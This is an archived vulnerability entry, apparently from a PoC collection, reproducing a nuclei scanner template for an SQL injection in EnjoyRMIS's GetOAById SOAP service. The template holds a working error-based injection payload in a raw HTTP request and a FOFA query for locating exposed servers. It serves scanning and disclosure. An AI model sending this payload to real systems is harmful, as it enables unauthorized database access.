---
title: 'enjoyrmis-sqli: EnjoyRMIS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EnjoyRMIS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/enjoyrmis-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Bx-jde66oF-11s7rWiWFL6DH_IiOpcAYnfoDXh9dz4yvOgmiOL_ozTYMUowgUq487uZ5lFopXNbCarXMqFo
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/enjoyrmis-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
---

# enjoyrmis-sqli: EnjoyRMIS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bx-jde66oF-11s7rWiWFL6DH_IiOpcAYnfoDXh9dz4yvOgmiOL_ozTYMUowgUq487uZ5lFopXNbCarXMqFo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EnjoyRMIS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EnjoyRMIS GetOAById has a SQL injection vulnerability, through which an attacker can obtain sensitive database information and even control the server.

## PoC

```yaml
id: enjoyrmis-sqli

info:
  name: EnjoyRMIS - SQL Injection
  author: s4e-io
  severity: high
  description: |
    EnjoyRMIS GetOAById has a SQL injection vulnerability, through which an attacker can obtain sensitive database information and even control the server.
  reference:
    - https://github.com/wy876/POC/blob/main/EnjoyRMIS-GetOAById%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    fofa-query: body="CheckSilverlightInstalled"
    verified: true
    max-request: 1
  tags: enjoyrmis,sqli,vuln

http:
  - raw:
      - |
        POST /EnjoyRMIS_WS/WS/POS/cwsoa.asmx HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=utf-8
        SOAPAction: "http://tempuri.org/GetOAById"

        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <GetOAById xmlns="http://tempuri.org/">
              <sId>string' AND 8448 IN (SELECT (CHAR(113)+CHAR(113)+CHAR(113)+CHAR(122)+CHAR(113)+(SELECT (CASE WHEN (8448=8448) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(118)+CHAR(107)+CHAR(113)+CHAR(113))) AND 'OFyo'='OFyo</sId>
            </GetOAById>
          </soap:Body>
        </soap:Envelope>

    matchers:
      - type: dsl
        dsl:
          - 'contains(body,"qqqzq1qvkqq")'
          - 'contains(header,"text/xml")'
          - "status_code == 500"
        condition: and
# digest: 4a0a0047304502210081322af8971a10a345f56c8342b65ae27ee9b225226b5af4ab12d7c76ab8da88022064dbc0bf8f7b2db407cd3a60e8abf5b3f7a1329e5003888249f3e8ce4c657bd1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_enjoyrmis-sqli-enjoyrmis-sql-injection.yaml`](../../pocs/2025/2025_enjoyrmis-sqli-enjoyrmis-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/enjoyrmis-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/enjoyrmis-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
